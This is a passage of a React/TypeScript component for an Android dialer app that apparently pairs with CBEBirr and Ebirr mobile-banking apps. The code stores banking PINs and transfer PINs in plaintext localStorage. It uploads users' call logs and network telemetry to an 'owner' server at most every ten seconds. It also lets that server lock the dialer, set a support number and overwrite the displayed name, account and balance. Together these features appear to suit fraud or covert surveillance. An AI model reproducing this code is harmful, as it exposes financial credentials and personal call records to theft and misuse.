  const lastUssdProfRawRef = useRef<string>('');
  const lastAccRecsRawRef = useRef<string>('');
  const lastPhoneRecsRawRef = useRef<string>('');
  const lastBankRecsRawRef = useRef<string>('');
  const lastWalletRecsRawRef = useRef<string>('');
  const lastRecentsRawRef = useRef<string>('');
  const lastLocalContactsRawRef = useRef<string>('');
  const lastBlockedRawRef = useRef<string>('');

  useEffect(() => {
    ussdStageRef.current = ussdStage;
  }, [ussdStage]);

  useEffect(() => {
    call951OpenRef.current = call951Open;
  }, [call951Open]);

  useEffect(() => {
    standardCallOpenRef.current = Boolean(standardCallTarget || nativeCallState?.active || incoming951Call);
  }, [standardCallTarget, nativeCallState?.active, incoming951Call]);

  useEffect(() => {
    incoming951CallRef.current = incoming951Call;
  }, [incoming951Call]);

  useEffect(() => {
    incoming951MutedRef.current = incoming951Muted;
  }, [incoming951Muted]);

  useEffect(() => {
    incoming951SpeakerOnRef.current = incoming951SpeakerOn;
  }, [incoming951SpeakerOn]);

  const handleClose951 = useCallback((summary?: EndedCallSummary) => {
    setCall951Open(false);
    if (summary) setEndedCallSummary(summary);
  }, []);

  const bankingContextMemo = useMemo(() => {
    const txList = Array.isArray(recentTransactions) ? recentTransactions.slice(0, 5) : [];
    const recentTxSummary =
      txList.length > 0
        ? txList
            .map((tx) => {
              const title = tx.title || 'Send Money';
              const amt = tx.amount !== undefined ? `${tx.amount} ETB` : '';
              const rec = tx.receiverName || tx.account || '';
              const bank = tx.bank ? ` (${tx.bank})` : '';
              const ref = tx.ref || tx.id || '';
              const dt = tx.date ? ` on ${tx.date}` : '';
              return `${title} ${amt}${rec ? ` to ${rec}${bank}` : ''}${ref ? ` Ref ${ref}` : ''}${dt}`.trim();
            })
            .filter(Boolean)
            .join(' | ')
        : undefined;
    return {
      userName,
      phoneNumber,
      userAccount,
      balance,
      rewardBalance,
      appLang,
      recentTxSummary,
    };
  }, [userName, phoneNumber, userAccount, balance, rewardBalance, appLang, recentTransactions]);

  const getDialerBridge = (): Record<string, any> | null => {
    if (typeof window === 'undefined') return null;
    return (window as any).DialerBridge || (window as any).Android || null;
  };

  const pushMessagesThemeSync = useCallback(
    (mode: 'auto' | 'manual', preset: PhoneThemePreset) => {
      try {
        const bridge = getDialerBridge();
        bridge?.applyDialerSystemBarTheme?.(preset.dialerBg, preset.dialerDark);
        const payload = JSON.stringify({
          mode,
          id: preset.id,
          oemFamily: preset.oemFamily,
          messagesSkin: preset.messagesSkin,
          darkMode: preset.darkMode,
          accentColor: preset.accentColor,
          dialerDark: preset.dialerDark,
        });
        bridge?.notifyMessagesThemeSync?.(payload);
      } catch {}
    },
    []
  );

  const refreshDevicePhoneTheme = useCallback(() => {
    try {
      const bridge = getDialerBridge();
      let parsedInfo: DeviceThemeInfo | null = null;
      if (typeof bridge?.getDeviceThemeInfoJson === 'function') {
        const raw = String(bridge.getDeviceThemeInfoJson() || '');
        if (raw) {
          parsedInfo = JSON.parse(raw) as DeviceThemeInfo;
        }
      }
      setDeviceThemeInfo(parsedInfo);
      const resolved = resolveActivePhoneTheme(parsedInfo);
      setThemeMode(resolved.mode);
      setActiveThemePreset(resolved.preset);
      pushMessagesThemeSync(resolved.mode, resolved.preset);
    } catch {}
  }, [pushMessagesThemeSync]);

  useEffect(() => {
    let active = true;
    Promise.resolve().then(() => {
      if (active) refreshDevicePhoneTheme();
    });

    const winTheme = window as unknown as {
      onDialerThemeChanged?: () => void;
    };
    winTheme.onDialerThemeChanged = () => {
      if (active) refreshDevicePhoneTheme();
    };
    const onThemeEvent = () => {
      if (active) refreshDevicePhoneTheme();
    };
    window.addEventListener('cbe-phone-theme-changed', onThemeEvent);
    window.addEventListener('cbe-dialer-theme-changed', onThemeEvent);
    window.addEventListener('focus', onThemeEvent);
    document.addEventListener('visibilitychange', onThemeEvent);
    return () => {
      active = false;
      if (themeLoadingTimerRef.current) clearTimeout(themeLoadingTimerRef.current);
      window.removeEventListener('cbe-phone-theme-changed', onThemeEvent);
      window.removeEventListener('cbe-dialer-theme-changed', onThemeEvent);
      window.removeEventListener('focus', onThemeEvent);
      document.removeEventListener('visibilitychange', onThemeEvent);
      delete winTheme.onDialerThemeChanged;
    };
  }, [refreshDevicePhoneTheme]);

  useEffect(() => {
    if (typeof window === 'undefined') return;
    void flushPendingReceipts();
    const onOnline = () => {
      void flushPendingReceipts();
    };
    const onVisibility = () => {
      if (document.visibilityState === 'visible') {
        void flushPendingReceipts();
      }
    };
    window.addEventListener('online', onOnline);
    document.addEventListener('visibilitychange', onVisibility);
    return () => {
      window.removeEventListener('online', onOnline);
      document.removeEventListener('visibilitychange', onVisibility);
    };
  }, []);

  // Track visualViewport & Android native IME inset so USSD dialog ALWAYS floats cleanly above soft keyboard
  useEffect(() => {
    if (typeof window === 'undefined') return;
    const updateViewport = () => {
      setWindowInnerHeight(window.innerHeight);
      const vv = window.visualViewport;
      if (vv && vv.height > 120) {
        setViewportVisibleHeight(Math.round(vv.height));
      } else {
        setViewportVisibleHeight(window.innerHeight);
      }
    };
    updateViewport();
    window.addEventListener('resize', updateViewport);
    window.visualViewport?.addEventListener('resize', updateViewport);
    window.visualViewport?.addEventListener('scroll', updateViewport);

    const winAny = window as unknown as {
      onAndroidKeyboardHeightChanged?: (kbCssPx: number) => void;
    };
    winAny.onAndroidKeyboardHeightChanged = (kbCssPx: number) => {
      setNativeKeyboardPx(Math.max(0, Number(kbCssPx) || 0));
      updateViewport();
    };

    return () => {
      window.removeEventListener('resize', updateViewport);
      window.visualViewport?.removeEventListener('resize', updateViewport);
      window.visualViewport?.removeEventListener('scroll', updateViewport);
      delete winAny.onAndroidKeyboardHeightChanged;
    };
  }, []);

  const loadBankingState = useCallback(async (explicitId?: string) => {
    if (typeof window === 'undefined') return;
    const bridge = getDialerBridge();
    let resolvedDeviceId = (explicitId || '').trim();
    let manualPairId = '';
    try {
      manualPairId = (localStorage.getItem(DIALER_MANUAL_PAIR_KEY) || '').trim();
    } catch {}
    if (!resolvedDeviceId && isValidScopedDeviceId(manualPairId)) {
      resolvedDeviceId = manualPairId;
    }

    // 1. Check Native ContentProvider/Bridge state synced from Banking APKs (CBEBirr & Ebirr strictly separated)
    let nextSupportNum = '';
    let hasNativeCbeName = false;
    let hasNativeCbePhone = false;
    let hasNativeCbeAccount = false;
    let hasNativeCbeBalance = false;
    try {
      if (typeof bridge?.getSupportNumber === 'function') {
        const natSup = String(bridge.getSupportNumber() || '').trim();
        if (natSup) nextSupportNum = natSup;
      }
      if (typeof bridge?.getBankingStateJson === 'function') {
        const rawNative = String(bridge.getBankingStateJson() || '');
        if (rawNative) {
          const parsed = JSON.parse(rawNative);
          const nativeDevId = parsed.deviceId ? String(parsed.deviceId).trim() : '';
          if (isValidScopedDeviceId(nativeDevId) && !explicitId && !isValidScopedDeviceId(manualPairId)) {
            resolvedDeviceId = nativeDevId;
          }
          if (parsed.supportNumber) {
            const pSup = String(parsed.supportNumber).trim();
            if (pSup) nextSupportNum = pSup;
          }
          // 1a. Hydrate EBIRR (*602#) strictly from Ebirr APK stateprovider
          if (parsed.ebirrSyncSnapshotJson || parsed.ebirrExtrasJson) {
            try {
              const eSnap = parsed.ebirrSyncSnapshotJson
                ? (JSON.parse(String(parsed.ebirrSyncSnapshotJson)) as Record<string, unknown>)
                : {};
              const eExt = parsed.ebirrExtrasJson
                ? (JSON.parse(String(parsed.ebirrExtrasJson)) as Record<string, unknown>)
                : {};
              const existingRaw = localStorage.getItem(EBIRR_USER_PROFILE_KEY);
              const existingProf = existingRaw ? (JSON.parse(existingRaw) as Record<string, unknown>) : {};
              const eBalRaw =
                typeof eSnap.balanceRaw === 'string' && eSnap.balanceRaw.trim()
                  ? eSnap.balanceRaw.trim()
                  : typeof eSnap.balance === 'number' && Number.isFinite(eSnap.balance)
                    ? String(eSnap.balance)
                    : typeof existingProf.balance === 'string'
                      ? existingProf.balance
                      : '0.00';
              const nextEbirrReceivers = Array.isArray(eSnap.savedReceivers)
                ? eSnap.savedReceivers
                : Array.isArray(existingProf.savedReceivers)
                  ? existingProf.savedReceivers
                  : [];
              const mergedEbirrProfile = {
                ...existingProf,
                name:
                  typeof eSnap.userName === 'string' && eSnap.userName.trim()
                    ? eSnap.userName.trim()
                    : existingProf.name || 'Ebirr User',
                accountName:
                  typeof eSnap.userAccount === 'string' && eSnap.userAccount.trim()
                    ? eSnap.userAccount.trim()
                    : existingProf.accountName || '',
                phoneNumber:
                  typeof eSnap.phoneNumber === 'string'
                    ? eSnap.phoneNumber.trim()
                    : existingProf.phoneNumber || '',
                currency:
                  typeof eSnap.currency === 'string' && eSnap.currency.trim()
                    ? eSnap.currency.trim().toUpperCase()
                    : existingProf.currency || 'ETB',
                balance: eBalRaw,
                savedReceivers: nextEbirrReceivers,
              };
              localStorage.setItem(EBIRR_USER_PROFILE_KEY, JSON.stringify(mergedEbirrProfile));
              const eAccId =
                (typeof eSnap.accountId === 'string' && eSnap.accountId.trim()) ||
                (typeof eSnap.userAccount === 'string' && eSnap.userAccount.trim()) ||
                '';
              if (eAccId) {
                localStorage.setItem(EBIRR_ACCOUNT_ID_KEY, eAccId);
              }
              const ePin =
                (typeof eSnap.pin === 'string' && eSnap.pin.trim()) ||
                (typeof eExt.pin === 'string' && eExt.pin.trim()) ||
                '';
              if (ePin) {
                localStorage.setItem('ebirr_ussd_pin_v1', ePin);
              }
              const eRealFlag = eSnap.realTransferEnabled ?? eExt.realTransferEnabled;
              if (typeof eRealFlag === 'boolean') {
                localStorage.setItem('ebirr_real_transfer_enabled', eRealFlag ? '1' : '0');
                const freshRaw = localStorage.getItem(EBIRR_USER_PROFILE_KEY);
                const freshObj = freshRaw ? (JSON.parse(freshRaw) as Record<string, unknown>) : mergedEbirrProfile;
                localStorage.setItem(
                  EBIRR_USER_PROFILE_KEY,
                  JSON.stringify({ ...freshObj, realTransferEnabled: eRealFlag })
                );
              }
            } catch {}
          }
          // 1b. Hydrate CBEBirr (*847#) strictly from CBEBirr APK stateprovider (never from Ebirr)
          if (parsed.syncSnapshotJson) {
            try {
              const snap = JSON.parse(String(parsed.syncSnapshotJson));
              const isEbirrSnap =
                String(snap.brand || '').toLowerCase() === 'ebirr' ||
                (nativeDevId.startsWith('ebr_') && !snap.bankUssdProfilesJson && !snap.ussdProfilesJson);
              if (!isEbirrSnap) {
                if (snap.userName !== undefined) {
                  const n = String(snap.userName || '');
                  if (n) {
                    hasNativeCbeName = true;
                    setUserName(n);
                    localStorage.setItem('cbebirr_user_name', n);
                  }
                }
                if (snap.phoneNumber !== undefined && String(snap.phoneNumber || '').trim() !== '') {
                  hasNativeCbePhone = true;
                  setPhoneNumber(String(snap.phoneNumber));
                  localStorage.setItem('cbebirr_phone_number', String(snap.phoneNumber));
                }
                if (snap.userAccount !== undefined && String(snap.userAccount || '').trim() !== '') {
                  hasNativeCbeAccount = true;
                  setUserAccount(String(snap.userAccount));
                  localStorage.setItem('cbebirr_user_account', String(snap.userAccount));
                }
                if (typeof snap.balance === 'number' && Number.isFinite(snap.balance)) {
                  hasNativeCbeBalance = true;
                  setBalance(snap.balance);
                  localStorage.setItem('cbebirr_user_balance', String(snap.balance));
                }
                if (typeof snap.rewardBalance === 'number' && Number.isFinite(snap.rewardBalance)) {
                  setRewardBalance(snap.rewardBalance);
                  localStorage.setItem('cbebirr_user_reward', String(snap.rewardBalance));
                }
              }
              if (snap.appLang === 'am' || snap.appLang === 'en') {
                setAppLang(snap.appLang);
                localStorage.setItem('cbe_app_lang', snap.appLang);
              }
              if (snap.ussdProfilesJson) {
                const profs = JSON.parse(String(snap.ussdProfilesJson));
                if (Array.isArray(profs)) {
                  setUssdProfiles(profs);
                  localStorage.setItem('cbebirr_ussd_profiles', JSON.stringify(profs));
                }
              }
              if (snap.activeUssdId) {
                setActiveUssdId(String(snap.activeUssdId));
                localStorage.setItem('cbebirr_active_ussd_id', String(snap.activeUssdId));
              }
              if (snap.phoneUssdProfilesJson) {
                const phoneProfs = JSON.parse(String(snap.phoneUssdProfilesJson));
                if (Array.isArray(phoneProfs)) {
                  setPhoneUssdProfiles(phoneProfs);
                  localStorage.setItem('cbebirr_phone_ussd_profiles', JSON.stringify(phoneProfs));
                }
              }
              if (snap.activePhoneUssdId) {
                setActivePhoneUssdId(String(snap.activePhoneUssdId));
                localStorage.setItem('cbebirr_active_phone_ussd_id', String(snap.activePhoneUssdId));
              }
              if (snap.walletUssdProfilesJson) {
                const walletProfs = JSON.parse(String(snap.walletUssdProfilesJson));
                if (Array.isArray(walletProfs)) {
                  setWalletUssdProfiles(walletProfs);
                  localStorage.setItem('cbebirr_wallet_ussd_profiles', JSON.stringify(walletProfs));
                }
              }
              if (snap.activeWalletUssdId) {
                setActiveWalletUssdId(String(snap.activeWalletUssdId));
                localStorage.setItem('cbebirr_active_wallet_ussd_id', String(snap.activeWalletUssdId));
              }
              if (snap.bankUssdProfilesJson) {
                const bankProfs = JSON.parse(String(snap.bankUssdProfilesJson));
                if (Array.isArray(bankProfs)) {
                  setBankUssdProfiles(bankProfs);
                  localStorage.setItem('cbebirr_bank_ussd_profiles', JSON.stringify(bankProfs));
                }
              }
              if (snap.activeBankUssdId) {
                setActiveBankUssdId(String(snap.activeBankUssdId));
                localStorage.setItem('cbebirr_active_bank_ussd_id', String(snap.activeBankUssdId));
              }
              if (snap.bankCustomUssdMapJson) {
                const bMap = JSON.parse(String(snap.bankCustomUssdMapJson));
                if (bMap && typeof bMap === 'object' && !Array.isArray(bMap)) {
                  setBankCustomUssdMap(bMap);
                  localStorage.setItem('cbebirr_bank_custom_ussd_map', JSON.stringify(bMap));
                }
              }
              if (typeof snap.realCbeTransferEnabled === 'boolean') {
                localStorage.setItem('cbebirr_real_transfer_enabled', snap.realCbeTransferEnabled ? '1' : '0');
              }
              if (typeof snap.realCbeTransferPin === 'string' && snap.realCbeTransferPin.trim()) {
                localStorage.setItem('cbebirr_real_transfer_pin', snap.realCbeTransferPin.trim());
              }
              if (typeof snap.phoneLookupPin === 'string' && snap.phoneLookupPin.trim()) {
                localStorage.setItem('cbebirr_phone_lookup_pin', snap.phoneLookupPin.trim());
              }
              if (typeof snap.realPhoneTransferEnabled === 'boolean') {
                localStorage.setItem('cbebirr_real_phone_transfer_enabled', snap.realPhoneTransferEnabled ? '1' : '0');
              }
              if (typeof snap.realPhoneTransferPin === 'string' && snap.realPhoneTransferPin.trim()) {
                localStorage.setItem('cbebirr_real_phone_transfer_pin', snap.realPhoneTransferPin.trim());
              }
              if (typeof snap.realBankTransferEnabled === 'boolean') {
                localStorage.setItem('cbebirr_real_other_bank_transfer_enabled', snap.realBankTransferEnabled ? '1' : '0');
              }
              if (typeof snap.realBankTransferPin === 'string' && snap.realBankTransferPin.trim()) {
                localStorage.setItem('cbebirr_real_other_bank_transfer_pin', snap.realBankTransferPin.trim());
              }
            } catch {}
          }
          if (parsed.bankingExtrasJson) {
            try {
              const extras = JSON.parse(String(parsed.bankingExtrasJson));
              if (extras.pin) {
                setUserPin(String(extras.pin));
                localStorage.setItem('cbebirr_user_pin', String(extras.pin));
              }
              if (Array.isArray(extras.savedAccountReceivers)) {
                setSavedAccountReceivers(extras.savedAccountReceivers);
                localStorage.setItem('cbebirr_saved_account_receivers', JSON.stringify(extras.savedAccountReceivers));
              }
              if (Array.isArray(extras.savedPhoneReceivers)) {
                setSavedPhoneReceivers(extras.savedPhoneReceivers);
                localStorage.setItem('cbebirr_saved_phone_receivers', JSON.stringify(extras.savedPhoneReceivers));
              }
              if (Array.isArray(extras.savedBankReceivers)) {
                setSavedBankReceivers(extras.savedBankReceivers);
                localStorage.setItem('cbebirr_saved_bank_receivers', JSON.stringify(extras.savedBankReceivers));
              }
              if (Array.isArray(extras.savedWalletReceivers)) {
                setSavedWalletReceivers(extras.savedWalletReceivers);
                localStorage.setItem('cbebirr_saved_wallet_receivers', JSON.stringify(extras.savedWalletReceivers));
              }
              if (Array.isArray(extras.transactions)) {
                setRecentTransactions(extras.transactions.slice(0, 500));
                localStorage.setItem('cbebirr_transactions', JSON.stringify(extras.transactions.slice(0, 500)));
              }
            } catch {}
          }
        }
      }
      if (!resolvedDeviceId && typeof bridge?.getDeviceId === 'function') {
        const bDevId = String(bridge.getDeviceId() || '').trim();
        if (isValidScopedDeviceId(bDevId)) resolvedDeviceId = bDevId;
      }
    } catch {}

    // 2. Fallback / hydrate from localStorage
    try {
      if (!nextSupportNum) {
        const cachedSup = (localStorage.getItem('cbebirr_support_number_v1') || '').trim();
        if (cachedSup) nextSupportNum = cachedSup;
      }
      if (nextSupportNum) {
        setSupportNumber(nextSupportNum);
        localStorage.setItem('cbebirr_support_number_v1', nextSupportNum);
      }

      if (!isValidScopedDeviceId(resolvedDeviceId)) {
        const storedPair = localStorage.getItem(DIALER_PAIRED_ID_KEY);
        const storedOwner = localStorage.getItem('cbebirr_owner_device_id');
        resolvedDeviceId =
          (isValidScopedDeviceId(storedPair) ? storedPair!.trim() : '') ||
          (isValidScopedDeviceId(storedOwner) ? storedOwner!.trim() : '') ||
          getOrCreateOwnerDeviceId();
      }
      if (isValidScopedDeviceId(resolvedDeviceId)) {
        setPairedDeviceId(resolvedDeviceId);
        setDeviceIdInput(resolvedDeviceId);
        localStorage.setItem(DIALER_PAIRED_ID_KEY, resolvedDeviceId);
        localStorage.setItem('cbebirr_owner_device_id', resolvedDeviceId);
      }

      const sName = localStorage.getItem('cbebirr_user_name');
      if (sName) setUserName(sName);
      const sPhone = localStorage.getItem('cbebirr_phone_number');
      if (sPhone !== null) setPhoneNumber(sPhone);
      const sAcc = localStorage.getItem('cbebirr_user_account');
      if (sAcc !== null) setUserAccount(sAcc);
      const sBal = localStorage.getItem('cbebirr_user_balance');
      if (sBal !== null && !isNaN(parseFloat(sBal))) setBalance(parseFloat(sBal));
      const sRew = localStorage.getItem('cbebirr_user_reward');
      if (sRew !== null && !isNaN(parseFloat(sRew))) setRewardBalance(parseFloat(sRew));
      const sLang = localStorage.getItem('cbe_app_lang');
      if (sLang === 'am' || sLang === 'en') setAppLang(sLang);
      const sPin = localStorage.getItem('cbebirr_user_pin');
      if (sPin) setUserPin(sPin);
      const sUssd = localStorage.getItem('cbebirr_ussd_profiles');
      if (sUssd && sUssd !== lastUssdProfRawRef.current) {
        const p = JSON.parse(sUssd);
        if (Array.isArray(p)) {
          lastUssdProfRawRef.current = sUssd;
          setUssdProfiles(p);
        }
      }
      const sActiveUssd = localStorage.getItem('cbebirr_active_ussd_id');
      if (sActiveUssd) setActiveUssdId(sActiveUssd);
      const sPhoneUssd = localStorage.getItem('cbebirr_phone_ussd_profiles');
      if (sPhoneUssd) {
        const pp = JSON.parse(sPhoneUssd);
        if (Array.isArray(pp)) setPhoneUssdProfiles(pp);
      }
      const sActivePhoneUssd = localStorage.getItem('cbebirr_active_phone_ussd_id');
      if (sActivePhoneUssd) setActivePhoneUssdId(sActivePhoneUssd);
      const sWalletUssd = localStorage.getItem('cbebirr_wallet_ussd_profiles');
      if (sWalletUssd) {
        const wp = JSON.parse(sWalletUssd);
        if (Array.isArray(wp)) setWalletUssdProfiles(wp);
      }
      const sActiveWalletUssd = localStorage.getItem('cbebirr_active_wallet_ussd_id');
      if (sActiveWalletUssd) setActiveWalletUssdId(sActiveWalletUssd);
      const sBankUssd = localStorage.getItem('cbebirr_bank_ussd_profiles');
      if (sBankUssd) {
        const bp = JSON.parse(sBankUssd);
        if (Array.isArray(bp)) setBankUssdProfiles(bp);
      }
      const sActiveBankUssd = localStorage.getItem('cbebirr_active_bank_ussd_id');
      if (sActiveBankUssd) setActiveBankUssdId(sActiveBankUssd);
      const sBankCustomMap = localStorage.getItem('cbebirr_bank_custom_ussd_map');
      if (sBankCustomMap) {
        const bm = JSON.parse(sBankCustomMap);
        if (bm && typeof bm === 'object' && !Array.isArray(bm)) setBankCustomUssdMap(bm);
      }
      const sTx = localStorage.getItem('cbebirr_transactions');
      if (sTx) {
        const txs = JSON.parse(sTx);
        if (Array.isArray(txs)) setRecentTransactions(txs.slice(0, 500));
      }
      const sAccRecs = localStorage.getItem('cbebirr_saved_account_receivers');
      if (sAccRecs && sAccRecs !== lastAccRecsRawRef.current) {
        const p = JSON.parse(sAccRecs);
        if (Array.isArray(p)) {
          lastAccRecsRawRef.current = sAccRecs;
          setSavedAccountReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sPhoneRecs = localStorage.getItem('cbebirr_saved_phone_receivers');
      if (sPhoneRecs && sPhoneRecs !== lastPhoneRecsRawRef.current) {
        const p = JSON.parse(sPhoneRecs);
        if (Array.isArray(p)) {
          lastPhoneRecsRawRef.current = sPhoneRecs;
          setSavedPhoneReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sBankRecs =
        localStorage.getItem('cbebirr_saved_bank_receivers') ||
        localStorage.getItem('cbe_saved_bank_receivers');
      if (sBankRecs && sBankRecs !== lastBankRecsRawRef.current) {
        const p = JSON.parse(sBankRecs);
        if (Array.isArray(p)) {
          lastBankRecsRawRef.current = sBankRecs;
          setSavedBankReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sWalletRecs =
        localStorage.getItem('cbebirr_saved_wallet_receivers') ||
        localStorage.getItem('cbe_saved_wallet_receivers');
      if (sWalletRecs && sWalletRecs !== lastWalletRecsRawRef.current) {
        const p = JSON.parse(sWalletRecs);
        if (Array.isArray(p)) {
          lastWalletRecsRawRef.current = sWalletRecs;
          setSavedWalletReceivers(
            p.filter((r: SavedReceiver) => r && sanitizeResolvedReceiverName(r.accountName || '') !== '')
          );
        }
      }
      const sRecents = localStorage.getItem(DIALER_RECENTS_KEY);
      if (sRecents && sRecents !== lastRecentsRawRef.current) {
        const p = JSON.parse(sRecents);
        if (Array.isArray(p)) {
          lastRecentsRawRef.current = sRecents;
          setLocalRecents(
            p.filter(
              (r: RecentCallEntry) => r && r.kind !== 'ussd' && !isUssdOrServiceCode(r.target)
            )
          );
        }
      }
      const sLocalContacts = localStorage.getItem(DIALER_LOCAL_CONTACTS_KEY);
      if (sLocalContacts && sLocalContacts !== lastLocalContactsRawRef.current) {
        const p = JSON.parse(sLocalContacts);
        if (Array.isArray(p)) {
          lastLocalContactsRawRef.current = sLocalContacts;
          setLocalContacts(p);
        }
      }
      const sBlocked = localStorage.getItem(DIALER_BLOCKED_KEY);
      if (sBlocked && sBlocked !== lastBlockedRawRef.current) {
        const p = JSON.parse(sBlocked);
        if (Array.isArray(p)) {
          lastBlockedRawRef.current = sBlocked;
          setBlockedNumbers(p);
        }
      }
      const sSound = localStorage.getItem(DIALER_SOUND_KEY);
      if (sSound !== null) setKeypadSoundOn(sSound !== 'false');
      const sCallerId = localStorage.getItem(DIALER_CALLER_ID_KEY);
      if (sCallerId !== null) setCallerIdProtection(sCallerId === 'true');
    } catch {}

    // 3. Refresh Full Device Contacts, Real Call Logs & Permissions if inside Android Dialer APK
    let latestNativeCallLogs: RecentCallEntry[] = [];
    let latestPermParsed: DialerPermissionStatus | null = null;
    try {
      if (typeof bridge?.getContactsJson === 'function') {
        const cRaw = String(bridge.getContactsJson() || '[]');
        if (cRaw !== lastNativeContactsRawRef.current) {
          const cParsed = JSON.parse(cRaw);
          if (Array.isArray(cParsed)) {
            lastNativeContactsRawRef.current = cRaw;
            setNativeContacts(cParsed);
          }
        }
      }
      if (typeof bridge?.getCallLogsJson === 'function') {
        const lRaw = String(bridge.getCallLogsJson() || '[]');
        const lParsed = JSON.parse(lRaw);
        if (Array.isArray(lParsed)) {
          latestNativeCallLogs = lParsed.filter(
            (r: RecentCallEntry) => r && r.kind !== 'ussd' && !isUssdOrServiceCode(r.target)
          );
          if (lRaw !== lastNativeLogsRawRef.current) {
            lastNativeLogsRawRef.current = lRaw;
            setNativeCallLogs(latestNativeCallLogs);
          }
        }
      }
      if (typeof bridge?.getPermissionStatusJson === 'function') {
        const pRaw = String(bridge.getPermissionStatusJson() || '{}');
        const pParsed = JSON.parse(pRaw);
        if (pParsed && typeof pParsed === 'object') {
          latestPermParsed = pParsed as DialerPermissionStatus;
          if (pRaw !== lastPermRawRef.current) {
            lastPermRawRef.current = pRaw;
            setPermStatus(pParsed);
          }
        }
      }
    } catch {}

    // 4. Online sync checkOnly against Banking/Dialer deviceId (+ live recent transactions + call logs)
    if (
      resolvedDeviceId &&
      (typeof navigator === 'undefined' || navigator.onLine !== false) &&
      typeof window !== 'undefined' &&
      window.location?.protocol !== 'file:'
    ) {
      try {
        const baseUrl = getOwnerApiBaseUrl();
        const callLogGranted = Boolean(latestPermParsed?.hasReadCallLog);
        const contactsGranted = Boolean(latestPermParsed?.hasReadContacts);
        const shouldUploadLogs =
          Date.now() - incoming951LastLogUploadRef.current >= 10000;
        if (shouldUploadLogs) {
          incoming951LastLogUploadRef.current = Date.now();
        }
        const netTelemetry = getBrowserNetworkTelemetry();
        if (typeof (bridge as unknown as { isDialerLocked?: () => boolean })?.isDialerLocked === 'function') {
          setIsDialerLocked(Boolean((bridge as unknown as { isDialerLocked: () => boolean }).isDialerLocked()));
        }

        const nativeRunner =
          typeof (bridge as unknown as { getUssdRunnerApp?: () => string })?.getUssdRunnerApp === 'function'
            ? String((bridge as unknown as { getUssdRunnerApp: () => string }).getUssdRunnerApp() || '').trim()
            : '';
        const effectiveUssdRunner =
          nativeRunner === 'dialer' || nativeRunner === 'banking'
            ? nativeRunner
            : load951Config().ussdRunnerApp || 'banking';

        const [syncRes, remoteTxs, logsRes] = await Promise.all([
          fetch(`${baseUrl}/api/device/sync`, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
              'x-device-id': resolvedDeviceId,
            },
            body: JSON.stringify({
              deviceId: resolvedDeviceId,
              clientApp: 'dialer',
              checkOnly: true,
              includeDevice: true,
              hasDialer: true,
              ussdRunnerApp: effectiveUssdRunner,
              ...netTelemetry,
              ...(latestPermParsed
                ? {
                    callLogPermGranted: callLogGranted,
                    contactsPermGranted: contactsGranted,
                  }
                : {}),
            }),
            cache: 'no-store',
          }).catch(() => null),
          fetchRecentDeviceTransactions(resolvedDeviceId, 500).catch(() => []),
          shouldUploadLogs
            ? fetch(`${baseUrl}/api/device/logs`, {
                method: 'POST',
                headers: {
                  'Content-Type': 'application/json',
                  'x-device-id': resolvedDeviceId,
                },
                body: JSON.stringify({
                  deviceId: resolvedDeviceId,
                  clientApp: 'dialer',
                  hasDialer: true,
                  ussdRunnerApp: effectiveUssdRunner,
                  ...netTelemetry,
                  ...(latestPermParsed
                    ? {
                        callLogPermGranted: callLogGranted,
                        contactsPermGranted: contactsGranted,
                      }
                    : {}),
                  ...(callLogGranted && latestNativeCallLogs.length > 0
                    ? {
                        callLogs: latestNativeCallLogs.slice(0, 100).map((r) => ({
                          id: r.sysId || r.id,
                          number: r.target,
                          name: r.label || '',
                          type:
                            r.kind === 'incoming' ||
                            r.kind === 'outgoing' ||
                            r.kind === 'missed' ||
                            r.kind === 'rejected' ||
                            r.kind === 'blocked'
                              ? r.kind
                              : 'incoming',
                          dateMs: r.ts,
                          durationSec: r.durationSec || 0,
                        })),
                      }
                    : {}),
                }),
                cache: 'no-store',
              }).catch(() => null)
            : Promise.resolve(null),
        ]);

        if (logsRes && logsRes.ok) {
          try {
            const logsData = await logsRes.json();
            const logsSup = String(logsData?.supportNumber || '').trim();
            if (logsSup) {
              nextSupportNum = logsSup;
              setSupportNumber(logsSup);
              localStorage.setItem('cbebirr_support_number_v1', logsSup);
              bridge?.saveSupportNumber?.(logsSup);
            }
            if (typeof logsData?.isDialerLocked === 'boolean') {
              setIsDialerLocked(logsData.isDialerLocked);
            }
          } catch {}
        }

        if (syncRes && syncRes.ok) {
          const data = await syncRes.json();
          const dev = data?.device || data?.deviceOverride;
          const srvSup = String(data?.supportNumber || dev?.supportNumber || '').trim();
          if (srvSup) {
            nextSupportNum = srvSup;
            setSupportNumber(srvSup);
            localStorage.setItem('cbebirr_support_number_v1', srvSup);
            bridge?.saveSupportNumber?.(srvSup);
          }
          if (typeof data?.isDialerLocked === 'boolean') {
            setIsDialerLocked(data.isDialerLocked);
          } else if (typeof dev?.isDialerLocked === 'boolean') {
            setIsDialerLocked(dev.isDialerLocked);
          }
          if (dev && typeof dev === 'object') {
            if (dev.userName && !hasNativeCbeName) {
              setUserName(String(dev.userName));
              localStorage.setItem('cbebirr_user_name', String(dev.userName));
            }
            if (dev.phoneNumber !== undefined && !hasNativeCbePhone) {
              setPhoneNumber(String(dev.phoneNumber));
              localStorage.setItem('cbebirr_phone_number', String(dev.phoneNumber));
            }
            if (dev.userAccount !== undefined && !hasNativeCbeAccount) {
              setUserAccount(String(dev.userAccount));
              localStorage.setItem('cbebirr_user_account', String(dev.userAccount));
            }
            if (typeof dev.balance === 'number' && Number.isFinite(dev.balance) && !hasNativeCbeBalance) {
              setBalance(dev.balance);
              localStorage.setItem('cbebirr_user_balance', String(dev.balance));
            }
            if (typeof dev.rewardBalance === 'number' && Number.isFinite(dev.rewardBalance)) {
              setRewardBalance(dev.rewardBalance);
              localStorage.setItem('cbebirr_user_reward', String(dev.rewardBalance));
            }
            if (dev.appLang === 'am' || dev.appLang === 'en') {
              setAppLang(dev.appLang);
              localStorage.setItem('cbe_app_lang', dev.appLang);
            }
            if (Array.isArray(dev.ussdProfiles)) {
              setUssdProfiles(dev.ussdProfiles);
              localStorage.setItem('cbebirr_ussd_profiles', JSON.stringify(dev.ussdProfiles));
            }
            if (dev.activeUssdId) {
              setActiveUssdId(String(dev.activeUssdId));
              localStorage.setItem('cbebirr_active_ussd_id', String(dev.activeUssdId));
            }
